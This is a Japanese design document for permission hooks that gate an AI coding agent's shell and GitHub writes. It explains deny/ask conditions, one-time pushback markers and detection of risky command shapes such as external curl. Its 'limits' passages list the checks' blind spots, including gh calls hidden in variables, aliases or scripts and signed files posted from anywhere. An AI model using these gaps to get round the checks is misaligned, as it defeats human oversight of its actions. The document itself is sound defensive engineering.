  - Copilot は型 `Bot` と ID `175728472` で見分ける (`GHP_COPILOT_REVIEWER`)。ログイン名は REST が `Copilot`、GraphQL が
    `copilot-pull-request-reviewer` と API で違うが、REST の `user.id` と GraphQL の Bot の `databaseId` は同じ値になる (2026-12 実測)
  - `{owner}` / `{repo}` のエンドポイントは、gh がカレントディレクトリの git リモートから埋めるので、hook 入力の `cwd` で問い合わせる。
    MCP の `owner` / `repo` は埋めないので、`{owner}` なら ask
- MCP は `tool_input` を jq で読み、方針の対象になるツールだけ判定する (`merge_pull_request` 等は判定しない)

base と静的ルール:

- `pr-comment-signature.sh` が deny しか返さないのは、routine (setup.sh を通らず base だけ読む) の書き込みを確認待ちで止めないため。
  読めない形と `--web` (本文をブラウザで人が書く) も、ここでは素通しになる
- 静的 ask の `Bash(gh api *--hostname*)` / `Bash(gh api *--input*)` は、CLAUDE.md の「ask は common に置く」の例外として base に置く。
  送信先の差し替えとボディ丸ごとの送信は routine でも止める
- 静的 ask の `Bash(gh api *=@*)` (base) と `Bash(gh pr create *)` (common) は外して hook に移した。静的ルールには「署名があれば allow」
  「下書きなら allow」の例外を書けないため。hook が異常終了したときの歯止めは無い

限界:

- `gh pr edit` などの書き込みの語や、gh api と本文のフィールド (`-f body=` 等。GraphQL の `body:` は `mutation` があるときだけ) が
  読めない形のコマンド (パイプ・複合・ヒアドキュメント) に現れると、grep のパターンや文書でも 1 回差し戻す (2 回目は ask)。
  gh api の語と同じく、実行されるかは読み分けない
- 読めない形のコマンドで本文そのものに `event=` / `event:` を含むと、もともと ask の書き込みと読み、差し戻さずに ask にする
- 本文ファイルの場所は制限しない。末尾に署名があるファイルなら、どこにあっても確認なしで GitHub へ出る。
  署名は行の中の部分一致で見るので、最後の 3 行のどれかに署名の文字列を含むファイル (JSONL のログなど) も署名付きと読む
- 変数・alias・スクリプトの中の gh は拾えない (gh api の節の限界と同じ)
- 下書きを経ない返信は、返信先のスレッドの先頭のコメントしか見ない。Copilot が始めたスレッドなら、途中で人が加わっていても確認なしで出る

self-test: `bash .claude/hooks/gh-write-policy.sh --self-test` (ライブラリの判定と hook の入口) /
`bash .claude/hooks/pr-comment-signature.sh --self-test`。gh api の入口は segment-allow.sh の self-test が見る。

## memory-guide-gate.sh の差し戻し条件

メモリ (`~/.claude/projects/<slug>/memory/` 配下の `*.md` と `MEMORY.md` 索引) への書き込みを、
`memory-guide` スキルを起動していないセッションに限って最初の 1 回だけ deny し、起動をモデルに促す
hook。`prefer-jq-over-python.sh` と同じく、deny の理由文だけがモデルに渡る性質を使って
人間の手を止めずに差し戻す。PreToolUse に加えて PostToolUse (matcher `Skill`) と
UserPromptExpansion にも登録する。

**起動は会話ログではなく hook のイベントで知る。**

- `transcript_path` の会話ログは非同期に書かれ、現在ターンの直近メッセージを含まないことがある
  (公式明記)。grep 方式は誤 deny → 再起動 → また誤 deny のループになりうるので使わない
- Skill ツールでの起動は PostToolUse (`tool_name: Skill`, `tool_input.skill: memory-guide`)、
  ユーザが `/memory-guide` と打った起動は UserPromptExpansion (`expansion_type: slash_command`,
  `command_name: memory-guide`) で、どちらもその場で発火する。`shadowed-skill-notice.sh` と同じ 2 イベント。
  ここで印ファイルを置く

印ファイル (`${TMPDIR}/claude-memory-guide-gate/<session_id>`) があれば素通しし、無ければ 1 回だけ deny して
印を置く。起動した後の最初の書き込みは差し戻さず、どちらのイベントも発火しない経路で読んだ場合も
差し戻しは 1 回で止まる。サブエージェントの中の起動 (hook 入力に `agent_id` がある) では印を置かない。
hook 入力の `session_id` は親と同じなので、置くと memory-guide を読んでいない親の書き込みまで素通しになる
(サブエージェント自身の最初の書き込みが 1 回差し戻されるだけで済む)。
印を置けないときは素通しに倒す (追跡できない以上、恒久 deny より安全)。対象は 2 通り:
`session_id` が想定外の形でパスを組み立てられない場合と、`mkdir` / 書き込みが失敗する場合
(TMPDIR が消えた・別ユーザ所有・容量不足)。後者で deny を返すと次回も印が無く、
「セッションにつき 1 回」のはずの差し戻しがセッション中ずっと続いてメモリを書けなくなる。

対象ツールは `Write` / `Edit` / `MultiEdit` / `NotebookEdit` に加えて **`Bash`**。auto mode では
ファイル編集を heredoc や `sed` で行うよう指示されるため、ファイル編集ツールだけを見張ると素通りする。
Bash 側の判定は「`.claude/projects/` と (`/memory/` or `MEMORY.md`) を含み、かつ
`>` / `tee` / `cp` / `mv` / `rm` / `sed -i` のいずれかを含む」という粗い痕跡判定。任意のシェルコマンドの
書き込み先は静的に決まらないので取りこぼしを減らす側に倒しており、メモリパスを引数に持つ読み取り
コマンドを巻き込むことがある。差し戻しがセッション 1 回きりなので誤検知の代償は 1 往復で頭打ちになる。

self-test: `bash .claude/hooks/memory-guide-gate.sh --self-test`

## cd-outside-workspace-gate.sh の差し戻し条件

作業ディレクトリ外へ `cd` した状態で相対パスを参照するコマンドを、セッション内で最初の 1 回だけ
deny し、絶対パスでの書き直しをモデルに促す PreToolUse hook。`prefer-jq-over-python.sh` /
`memory-guide-gate.sh` と同じ deny の型。

**確認が出るかどうかは静的に再現できない。** 実測 (2026-09。断りのない行はすべて作業ディレクトリ外へ `cd` した後):

| コマンド | 結果 |
|---|---|
| `echo ok` | 通る |
| `head -1 CLAUDE.md` | 通る |
| `grep -c dotfiles CLAUDE.md` | 通る |
| `ls src` / `ls .` | 通る |
| `head -1 ../../dotfiles/CLAUDE.md` | 通る (解決先が作業ディレクトリ内) |
| `grep -c . CLAUDE.md` | **確認が出る** |
| 複合コマンド (`cd` + `echo` + `gh issue list` + `grep` + `head`) | **確認が出る** |
| `grep -c . /abs/<外部>/CLAUDE.md` (cd 無し・絶対パス) | 通る |

「外部へ cd + 相対パス参照」では確認は出ない。単一ファイルでもディレクトリでも `.` でも通る。
`grep` は `permissions.allow` に載っているのに `grep -c . CLAUDE.md` だけが止まるので、判定して
いるのは静的ルールでも hook でもなく **auto mode の分類器**と考えるのが筋 (この文書の
safe-prefix 節に「auto mode 下では allow 外でも確認なしで通るものがある」と記録したのと同じ
仕組みが、緩める方向だけでなく厳しくする方向にも働いている)。つまり確認が出る形を hook 側で
先読みすることは原理的にできない。

**なので、この hook が deny する根拠は「確認が出るから」ではなく「書き方の規律」。** cwd を
作業ディレクトリの外へ移すと相対パスの指す先が cwd 依存になり、読み手にも後続セグメントにも
曖昧になる。絶対パスなら cwd に依存しない。書き換え先が通ることは対照実験で確認済み — 止まった
`cd <外部> && grep -c . CLAUDE.md` に対し `grep -c . /abs/<外部>/CLAUDE.md` は通る。
hook の理由文は簡潔さのため「毎回確認ダイアログになります」と書いているが、厳密には分類器依存。
案内先が常に通る点は上記のとおり実測済みなので、モデルへの指示としては実害がない。

deny を返す条件 (すべて満たすとき):

- セグメントに `cd <パス>` があり、移動先が作業ディレクトリのいずれの配下でもない
- その後続セグメントに、移動先に**実在する**ファイル / ディレクトリを指す相対パス引数がある

判定の要点:

- **相対パスかどうかは実在チェックで決める。** 任意のコマンドのどの引数がパスかは静的に決まらない。
  語形の推測 (ドットを含む・拡張子がある) より誤検知が少ない。1 トークン目 (コマンド名) は飛ばす —
  `cd /repo && make` で `/repo/make` が実在しても誤検知しないため
- **`.` と `..` は相対パス引数に数えない。** `[ -e "$dir/." ]` は常に真になるので、`grep -c . file`
  のような正規表現引数まで全部拾ってしまう
- **一時ディレクトリ (`/tmp` / `/private/tmp` / `/var/folders` / `$TMPDIR`) は作業ディレクトリ扱いにする。**
  Claude Code はこれらへの cd を確認に落とさない (実測)。除外しないと scratchpad での一時ファイル作業が
  丸ごと誤 deny になる (実ログ計測で無視できない割合を占めた)
- **作業ディレクトリ一覧は完全には再現できない。** hook 入力 JSON に `cwd` は入るが
  `additionalDirectories` は入らない。`~/.claude/settings.json` と cwd 側の `settings.local.json` /
  `settings.json` を読んで一覧を広く取るが、`--add-dir` フラグ由来は取りこぼす。取りこぼすと誤 deny に
  なるので、一覧が空なら判定を放棄する
- 引数なしの `cd` (= `$HOME`) と `cd -` は移動先がコマンド文字列から確定しないので対象外。heredoc
  (`<<`) を含むコマンドも対象外 (本文が実コマンドとして並んで見える)
- パス正規化に `readlink -f` を使わない。macOS の readlink は存在しないパスを解決できず黙って空を返し、
  空になると前方一致が全部外れて「外部」と誤判定する。`.` / `..` / 重複スラッシュの畳み込みは
  ファイルシステムに触らない文字列処理だけで行う (単語分割も使わない — パスに `*` があると glob 展開で
  別のパスに化ける)

**セッションにつき 1 回だけ deny する。** `cd <repo> && npm test` のように cwd 依存で絶対パスに
書き換えようがないコマンドがあるため。毎回 deny だと案内どおり直せず無限ループになる。1 回で打ち切れば、
書き換えられる形は 1 往復で直り、書き換えられない形は 2 回目にそのまま通る (静的ルールの ask に落ちるだけ)。
印ファイルは `${TMPDIR}/claude-cd-outside-workspace-gate/<session_id>` で、置けないときは素通しに倒す
(`memory-guide-gate.sh` と同じ理由)。

理由文は絶対パス・`git -C <path> <サブコマンド>`・`gh <サブコマンド> -R <owner>/<repo>` の 3 つを案内する。
**この 3 形が hook 自身の判定に当たらないことを self-test で固定してある** — 案内先が塞がれていると、
モデルが言われたとおり直しても同じ差し戻しに戻るため。

self-test: `bash .claude/hooks/cd-outside-workspace-gate.sh --self-test`

## 長い複合コマンドの差し戻し (split gate)

`escalate-unsafe-bash.sh` と `segment-allow.sh` の PreToolUse は、確認 (ask) になるコマンドが長い複合コマンドなら、
**同じコマンドの 1 回目だけ** ask の代わりに deny を返し、確認が要る部分だけを短い単独の呼び出しに分けて
出し直すようモデルに伝える。部品は `lib/bash-safety.sh` の `split_gate_*`。

確認ダイアログにはコマンドの全文が出る。長い複合コマンドでは、確認の理由になった部分 (外部宛ての curl・
git の `--output`・gh api の書き込み等) を探さないと見つからず、理由文に色も付けられない。分けさせて、
確認が要る部分だけが短いコマンドとしてダイアログに出るようにするのが狙い。分けた残りは単独で判定し直されるので、
別の確認になることはありうる。2026-11 に直近 3 週間のログを数えると、Bash の確認ダイアログの大半は
自作 hook の ask によるもので (ログの `permissionDecision.reasonCode` が `hook:PreToolUse`)、そのほとんどが
区切りの 2 つ以上ある複合コマンドだった。

- 差し戻す条件 (`split_gate_wants_split`): パイプ以外の区切り (`;` `&&` `||` `&` 改行) で 2 つ以上に分かれる。
  **パイプラインは 1 単位**として数える。当たったコマンドが `| grep … | head` を連れていても、それごと 1 つの呼び出しに
  すれば 1 行で読めるため (パイプで分けさせると、分けた形がまた差し戻される)。
  1 行で 120 字以下ならダイアログでそのまま読めるので差し戻さない。区切りを数える長さの上限
  (bash 5 は 8000 字、bash 3.2 は 2000 字。`split_with_separator` が 1 文字ずつ回すため) を超えたら、数えずに差し戻す。
  `cmd &>file` の `&` は `split_with_separator` が区切りと読むので、`>` で始まる要素はリダイレクトの残りとして数えない
- **`cd` / `pushd` / `popd` が語として現れるコマンドは差し戻さない** (`split_gate_wants_split` の `_SPLIT_GATE_CD_RE`)。
  クォート・バックスラッシュ・バッククォートを消してから見る (`"cd"` / `\cd` も bash は cd として実行する。
  git の書き込みの語も同じく消してから、大小文字を問わずに見る。glob で書いた `g?t push` とサブコマンドの位置の
  glob `git p?sh` も書き込みとして扱う)。
  cwd は呼び出しをまたいで持ち越されないことがある (作業ディレクトリの外への `cd` は次の呼び出しに残らない)。
  `cd /別のリポ` と `git add .` を分けると、git add が元の cwd のリポで確認なしで走る (add / commit はどのリポでも通る)。
  cd + 相対パスのスキル実行も、`cd` と分けると相対パスの解決先が hook と実行時でずれる形に戻る
- **git の add / commit / push を含むコマンドは、分けた後にどれも確認なしで通りうるときだけ差し戻す**
  (`segment-allow.sh` の `_split_git_writes_permitted` が確かめて、`split_gate_wants_split` の第 2 引数に 1 を渡す)。
  分けた add・commit・push は 1 つずつ判定し直されるので、add / commit と一覧に載ったリポへの push なら確認なしで通るが、
  載っていないリポへの push を含むと、1 回だった確認が増えるだけになる。環境を変えうる前段 (変数の代入・export 等。
  分けると持ち越されない) があるとき、引数が確認なしで通らない形 (add -f・commit --no-verify・push の強制・一覧外の
  リモートへの push 等。push は位置引数の行き先で判定する) のとき、git の書き込みのセグメントにクォート外の展開・リダイレクト・
  glob・空の引数があるとき (`is_safe_segment` と同じ条件。分けても確認が残る)、サブコマンドの位置に glob があるとき、push の前で
  行き先を変えうる操作 (git checkout 等) をしているか push がどのリポへの操作か読めないとき、コマンドが
  `PRETOOL_MAX_CHARS` を超えるとき (区切りの解析が 1 文字ずつで遅いため) も差し戻さない。一覧を知らない
  `escalate-unsafe-bash.sh` は 1 を渡さないので、git の書き込みが語として現れるコマンドを差し戻さない
  (`has_dangerous_shape` の `DANGER_NO_SPLIT` もこれを止めるが、そちらはその判定が最初に当たったときしか立たず、
  `segment-allow.sh` は見ないので、両 hook が通る `split_gate_wants_split` で止める)
- ヒアドキュメントの中身や、`for` / `if` などの制御構文の本体が当たったコマンドは分けられず、そのまま出し直して
  確認になるまで 1 往復増える
- 分けると hook の確認そのものが消える場合がある。gh api の読み取りが、同居する変数や許可リスト外のコマンドのせいで
  確認になっていた形と、コマンド全体を走査する判定 (git のオプション・スキル実行) が別のコマンドの字面に当たっていた形。
  分けた各単位は同じ判定を受け直すので、確認が要る部分は単位の側で確認になる
- **同じコマンドの 2 回目は ask にする** (`split_gate_claim`)。分けられない形 (ヒアドキュメントの中身が当たった等) でも、
  そのまま出し直せば確認に回るので、差し戻しが繰り返されない。印は `${TMPDIR}/claude-split-gate/<session_id>` に
  コマンドの指紋 (cksum) を 1 行ずつ並べる。2 つの hook は同じ印のファイルを使う。印を置けない
  (session_id が無い・書き込めない) ときは差し戻さずに ask に倒す (2 回目を見分けられないため)
- 2 つの hook が同じコマンドに別の判定を返しても、PreToolUse は `deny` > `defer` > `ask` > `allow` の順で
  厳しい方が勝つ (hooks.md) ので、片方の deny で差し戻しになる
- 理由文 (`split_gate_reason`) は、ask にしたときの理由文に「出し直し方」を添える。**確認を避ける書き換え
  (別のコマンドへの置き換え・スクリプトファイルへの移し替え) をしないよう明記している**。スクリプトファイルに移すと、
  hook がコマンドの字面で見ていた危険形 (curl の外部宛て・git の `--output` 等) が見えなくなるため
- 案内どおり分けた形 (1 行の短い単独コマンド) が差し戻されずに ask になることは、両 hook の self-test で固定してある
- 対象外: 静的 ask ルールと、Claude Code 自身の判定 (複合コマンドの一部が許可ルールに当たらない等) による確認。
  hook からはダイアログが出るかどうかを事前に知れない

### 確認の理由文に該当箇所を添える

- `escalate-unsafe-bash.sh` は理由文に `該当箇所 (N 行目): …前【当たった文字列】後…` を添える (`excerpt_around`。
  1 行のコマンドでは行番号を省く)。当たった文字列は `has_dangerous_shape` が `DANGER_NEEDLE` に残す。
  サブシェルにすると残らないので、`has_dangerous_shape "$cmd" >/dev/null` と同じシェルで呼ぶ
- 示すのは、直後が語の文字 (英数字・`_`・`-`) でない最初の箇所。`--output` は `--output-indicator-new` の中にも
  現れるので、最初の部分一致を示すと無害な箇所を指してしまう。そういう箇所が無ければ最初の部分一致を示す
- git のオプション判定はクォートとバックスラッシュを消した文字列で当てるので、`--out""put` のように
  元のコマンドに字面で現れない形は位置を特定できない。その場合は特定できなかったと書く
- `segment-allow.sh` の該当箇所 (gh api が現れる行) は、複数行のコマンドなら行末に行番号を添える
